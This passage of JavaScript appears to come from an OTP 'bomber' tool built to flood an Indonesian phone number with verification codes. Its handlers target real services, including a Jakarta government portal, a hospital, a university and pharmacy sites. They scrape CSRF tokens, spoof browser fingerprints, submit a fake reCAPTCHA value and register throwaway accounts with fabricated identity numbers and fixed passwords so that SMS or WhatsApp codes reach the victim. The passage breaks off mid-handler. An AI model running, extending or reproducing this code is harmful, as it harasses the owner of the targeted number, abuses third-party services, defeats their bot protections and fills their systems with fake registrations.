                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.tiptop.co.id/membership/register/new_member', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let token = null;
                    const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (inputMatch) token = inputMatch[1];
                    if (!token) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) token = metaMatch[1];
                    }
                    if (!token) return getResp;

                    const memberId = String(Math.floor(Math.random() * 900000) + 100000);

                    return fetchApi('https://www.tiptop.co.id/membership/jatis-otp/send', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.tiptop.co.id',
                            'referer': 'https://www.tiptop.co.id/membership/register/verification',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: token,
                            phone_no: raw,
                            purpose: 'registration',
                            new_or_old: 'new',
                            member_id: memberId
                        }).toString()
                    });
                }, (data) => data?.status === '200')
            },

            // SMC
            {
                name: 'SMC',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.smc-hospital.com/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let token = null;
                    const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (metaMatch) token = metaMatch[1];
                    if (!token) {
                        const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                        if (inputMatch) token = inputMatch[1];
                    }
                    if (!token) {
                        const regexMatch = html.match(/name="_token" value="([^"]+)"/);
                        if (regexMatch) token = regexMatch[1];
                    }
                    if (!token) return getResp;

                    return fetchApi('https://www.smc-hospital.com/submit-phone', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.smc-hospital.com',
                            'referer': 'https://www.smc-hospital.com/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: token,
                            phone_number: raw
                        }).toString()
                    });
                }, (data) => data?.status === 200)
            },

            // TERIK
            {
                name: 'TERIK',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: Math.floor(Math.random() * 4) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 900 + 100)}@gmail.com`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.sys.terik.id/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.sys.terik.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let token = '';
                    const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (inputMatch) token = inputMatch[1];
                    if (!token) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) token = metaMatch[1];
                    }
                    if (!token) return getResp;

                    const regResp = await fetchApi('https://www.sys.terik.id/proses-register', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/javascript, */*; q=0.01',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Connection': 'keep-alive',
                            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'Origin': 'https://www.sys.terik.id',
                            'Referer': 'https://www.sys.terik.id/register',
                            'Sec-Fetch-Dest': 'empty',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Site': 'same-origin',
                            'User-Agent': profile.userAgent,
                            'X-Requested-With': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: token,
                            name: randomName,
                            email: randomEmail,
                            nomor: raw,
                            kode_referral: '',
                            accept: 'on'
                        }).toString()
                    });

                    try {
                        const regData = await regResp.clone().json();
                        if (regData?.redirect) {
                            const redirectResp = await fetchApi(regData.redirect, {
                                headers: {
                                    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                                    'accept-language': getRandomAcceptLanguage(),
                                    'referer': 'https://www.sys.terik.id/',
                                    'user-agent': profile.userAgent,
                                    'cookie': cookieJar
                                }
                            });
                            return redirectResp;
                        }
                    } catch (e) {
                    }

                    return regResp;
                }, (data, response) => {
                    if (data?.redirect) return true;
                    if (response?.status === 200 || response?.status === 422) return true;
                    return false;
                })
            },

            // UNIAS
            {
                name: 'UNIAS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: Math.floor(Math.random() * 4) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomNik = Array.from({length: 16}, () => '0123456789'[Math.floor(Math.random() * 10)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 900 + 100)}@gmail.com`;
                    const randomPassword = 'Hahaha' + Math.floor(Math.random() * 9000 + 1000) + '@';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://pmb.unias.ac.id/buat-akun', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://pmb.unias.ac.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    let token = '';
                    const tokenMatch = cookieJar.match(/token-pmb-unias=([^;]+)/);
                    if (tokenMatch) {
                        token = tokenMatch[1];
                    } else {
                        const html = await getResp.text();
                        const inputMatch = html.match(/<input[^>]*name="token-pmb-unias"[^>]*value="([^"]+)"/);
                        if (inputMatch) token = inputMatch[1];
                    }
                    if (!token) return getResp;

                    const boundary = '----WebKitFormBoundary' + Array.from({length: 16}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 62)]).join('');

                    const fields = {
                        'token-pmb-unias': token,
                        nama_lengkap: randomName,
                        nik: randomNik,
                        jenis_kelamin: Math.random() > 0.5 ? 'L' : 'P',
                        no_hp: raw,
                        email: randomEmail,
                        pass_b: randomPassword,
                        pass_c: randomPassword,
                        referal: 'Sosialisasi Disekolah',
                        catatan_referal: '',
                        catatan_lainnya: ''
                    };

                    const lines = [];
                    for (const [key, value] of Object.entries(fields)) {
                        lines.push(`--${boundary}`);
                        lines.push(`Content-Disposition: form-data; name="${key}"`);
                        lines.push('');
                        lines.push(String(value));
                    }
                    lines.push(`--${boundary}--`);
                    lines.push('');

                    const body = lines.join('\r\n');

                    const regResp = await fetchApi('https://pmb.unias.ac.id/home/buat-akun-save', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': `multipart/form-data; boundary=${boundary}`,
                            'origin': 'https://pmb.unias.ac.id',
                            'referer': 'https://pmb.unias.ac.id/buat-akun',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: Buffer.from(body, 'utf-8')
                    });

                    if (regResp.status === 302 || regResp.status === 200) {
                        const redirectUrl = regResp.headers.get('location');
                        if (redirectUrl) {
                            const verifyResp = await fetchApi(redirectUrl.startsWith('http') ? redirectUrl : `https://pmb.unias.ac.id${redirectUrl}`, {
                                headers: {
                                    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                                    'accept-language': getRandomAcceptLanguage(),
                                    'referer': 'https://pmb.unias.ac.id/',
                                    'sec-ch-ua': profile.secChUa,
                                    'sec-ch-ua-mobile': profile.secChUaMobile,
                                    'sec-ch-ua-platform': profile.secChUaPlatform,
                                    'upgrade-insecure-requests': '1',
                                    'user-agent': profile.userAgent,
                                    'cookie': cookieJar
                                }
                            });
                            return verifyResp;
                        }
                    }

                    return regResp;
                }, (data, response) => {
                    if (response?.status === 200 || response?.status === 302) return true;
                    return false;
                })
            },

            // DCKTRP
            {
                name: 'DCKTRP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: Math.floor(Math.random() * 4) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 900 + 100)}@gmail.com`;
                    const randomNip = Array.from({length: 18}, () => '0123456789'[Math.floor(Math.random() * 10)]).join('');
                    const randomAlamat = Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const dummyRecaptcha = Array.from({length: Math.floor(Math.random() * 400) + 800}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'[Math.floor(Math.random() *64)]).join('');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://dcktrp.jakarta.go.id/satuakses/app/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://dcktrp.jakarta.go.id/satuakses/forgot-password',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = null;
                    const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (metaMatch) csrfToken = metaMatch[1];
                    if (!csrfToken) {
                        const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                        if (inputMatch) csrfToken = inputMatch[1];
                    }
                    if (!csrfToken) {
                        const cookieMatch = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
                        if (cookieMatch) csrfToken = cookieMatch[1];
                    }
                    if (!csrfToken) return getResp;

                    const boundary = '----WebKitFormBoundary' + Array.from({length: 16}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 62)]).join('');

                    const fields = {
                        _token: csrfToken,
                        id_user_group: '4c260db7-c139-4889-8d5a-3b081efa91cc',
                        asn_nrk: '',
                        asn_email: '',
                        asn_otp: '',
                        nama_lengkap: randomName,
                        nip: randomNip,
                        alamat: randomAlamat,
                        rt: '001',
                        rw: '001',
                        provinsiSelect: '12',
                        kabupatenSelect: '1204',
                        kecamatanSelect: '120406',
                        id_wilayah: '1204062017',
                        email: randomEmail,
                        phone: raw,
                        lembaga_group: '66a21c82-8cab-4ae6-a18f-19187673c91e',
                        nama_kementerian: 'e485f6db-288a-4f09-bc0a-10db04833fcc',
                        password: 'Hahaha666@',
                        password_confirm: 'Hahaha666@',
                        'g-recaptcha-response': dummyRecaptcha,
                        tnc_confirmation: '1'
                    };

                    const multipart = [];
                    for (const [key, value] of Object.entries(fields)) {
                        multipart.push(`--${boundary}`);
                        multipart.push(`Content-Disposition: form-data; name="${key}"`);
                        multipart.push('');
                        multipart.push(String(value));
                    }
                    multipart.push(`--${boundary}--`);
                    multipart.push('');
                    const body = multipart.join('\r\n');

                    const regResp = await fetchApi('https://dcktrp.jakarta.go.id/satuakses/register', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': `multipart/form-data; boundary=${boundary}`,
                            'origin': 'https://dcktrp.jakarta.go.id',
                            'referer': 'https://dcktrp.jakarta.go.id/satuakses/app/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: Buffer.from(body, 'utf-8')
                    });

                    if (regResp.status === 200) return regResp;

                    return fetchApi('https://dcktrp.jakarta.go.id/satuakses/ajax/resend-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://dcktrp.jakarta.go.id',
                            'referer': 'https://dcktrp.jakarta.go.id/satuakses/app/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            phone: raw,
                            email: randomEmail,
                            verification_method: 'whatsapp'
                        })
                    });
                }, (data) => data?.status === 'success')
            },

            // ORGWATER
            {
                name: 'ORGWATER',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+62' + raw.substring(2);
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://orgwater.com/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let token = '';
                    const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (inputMatch) token = inputMatch[1];
                    if (!token) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) token = metaMatch[1];
                    }
                    if (!token) return getResp;

                    return fetchApi('https://orgwater.com/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://orgwater.com',
                            'referer': 'https://orgwater.com/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: token,
                            phone: raw
                        }).toString()
                    });
                }, (data) => data?.status === 'success')
            },

            // DAWRATI
            {
                name: 'DAWRATI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+62' + raw.substring(2);
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;

                    const randomName = Array.from({length: Math.floor(Math.random() * 6) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 900 + 100)}@gmail.com`;

                    return fetchApi('https://services.leadconnectorhq.com/hooks/iNaqmWOFMpaNowgoQpO9/webhook-trigger/f5c8e514-8470-429b-8c6f-40fa2d0023d8', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://dawrati.ai',
                            'referer': 'https://dawrati.ai/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            first_name: randomName,
                            last_name: '',
                            full_name: randomName,
                            email: randomEmail,
                            phone: raw
                        })
                    });
                }, (data) => {
                    if (data?.status && String(data.status).includes('Success')) return true;
                    return false;
                })
            },

            // OPAPER
            {
                name: 'OPAPER',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone, countryCode;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                        countryCode = '62';
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                        countryCode = '62';
                    } else {
                        formattedPhone = raw;
                        countryCode = '62';
                    }

                    const baseHeaders = {
                        'accept': '*/*',
                        'accept-language': 'null',
                        'content-type': 'application/json',
                        'op-au': 'null',
                        'op-user-id': 'null',
                        'origin': 'https://dashboard.opaper.app',
                        'referer': 'https://dashboard.opaper.app/',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'user-agent': profile.userAgent,
                        'x-login-client': 'DASHBOARD'
                    };

                    const checkResp = await fetchApi('https://api.opaper.app/auth/v1/phone-number/check', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({
                            phone_number: formattedPhone,
                            country_code: countryCode
                        })
                    });

                    const checkData = await checkResp.json();
                    if (checkData?.code !== 200) return checkResp;

                    return fetchApi('https://api.opaper.app/auth/v1/otp/send', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({
                            phone_number: formattedPhone,
                            country_code: countryCode,
                            channel: 'whatsapp',
                            purpose: 'signup'
                        })
                    });
                }, (data) => data?.code === 200 && data?.data?.session_id !== undefined)
            },

            // SUNSETDIKEBUN
            {
                name: 'SUNSETDIKEBUN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const phonecode = '62';
                    const name = Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const email = `${Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}@gmail.com`;
                    const nik = Array.from({length: 16}, () => '0123456789'[Math.floor(Math.random() * 10)]).join('');
                    const password = 'Hahaha666';
                    const dob = `${Math.floor(Math.random() * 36) + 1970}-${String(Math.floor(Math.random() * 12) + 1).padStart(2, '0')}-${String(Math.floor(Math.random() * 28) + 1).padStart(2, '0')}`;
                    const gender = Math.random() > 0.5 ? 'male' : 'female';
                    const regional = ['Kota Bogor', 'Jakarta Selatan', 'Bandung', 'Denpasar', 'Kota Surabaya'][Math.floor(Math.random() * 5)];
                    const employment = ['Karyawan', 'Freelancer', 'Wirausaha', 'Pelajar/Mahasiswa'][Math.floor(Math.random() * 4)];


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://sunsetdikebun.id/signup', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = '';
                    const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (metaMatch) csrfToken = metaMatch[1];
                    if (!csrfToken) {
                        const livewireMatch = html.match(/data-csrf="([^"]+)"/);
                        if (livewireMatch) csrfToken = livewireMatch[1];
                    }
                    if (!csrfToken) return getResp;

                    try {
                        await fetchApi('https://sunsetdikebun.id/register', {
                            method: 'POST',
                            headers: {
                                'accept': 'application/json',
                                'accept-language': getRandomAcceptLanguage(),
                                'content-type': 'application/json',
                                'origin': 'https://sunsetdikebun.id',
                                'referer': 'https://sunsetdikebun.id/signup',
                                'sec-ch-ua': profile.secChUa,
                                'sec-ch-ua-mobile': profile.secChUaMobile,
                                'sec-ch-ua-platform': profile.secChUaPlatform,
                                'user-agent': profile.userAgent,
                                'x-csrf-token': csrfToken,
                                'cookie': cookieJar
                            },
                            body: JSON.stringify({
                                name: name,
                                email: email,
                                phonecode: phonecode,
                                phone: raw,
                                nik: nik,
                                date_of_birth: dob,
                                password: password,
                                gender: gender,
                                regional: regional,
                                employment: employment
                            })
                        });
                    } catch (e) {
                    }

                    return fetchApi('https://sunsetdikebun.id/request-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://sunsetdikebun.id',
                            'referer': 'https://sunsetdikebun.id/forgot',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            phone: raw,
                            phonecode: phonecode
                        })
                    });
                }, (data) => data?.status === true)
            },

            // GOAPOTIK
            {
                name: 'GOAPOTIK',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const phoneHex = Buffer.from(raw, 'utf8').toString('hex');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://m.goapotik.com/auth/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://m.goapotik.com/api/auth/register/phone', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://m.goapotik.com',
                            'referer': 'https://m.goapotik.com/auth/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            telephone: phoneHex,
                            iv: '00000000000000000000000000000000',
                            type: 'wa'
                        })
                    });
                }, (data) => data?.code === '2000')
            },

            // MITHAQ
            {
                name: 'MITHAQ',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = '+62' + raw;
                    else raw = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://mithaq.life/mithaq-register/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let nonce = null;
                    const nonceMatch = html.match(/nonce["']\s*:\s*["']([^"']+)["']/);
                    if (nonceMatch) nonce = nonceMatch[1];
                    if (!nonce) {
                        const inputMatch = html.match(/name="woa_ajax_nonce"\s+value="([^"]+)"/);
                        if (inputMatch) nonce = inputMatch[1];
                    }
                    if (!nonce) nonce = '95f7d56fbc';

                    return fetchApi('https://mithaq.life/wp-admin/admin-ajax.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
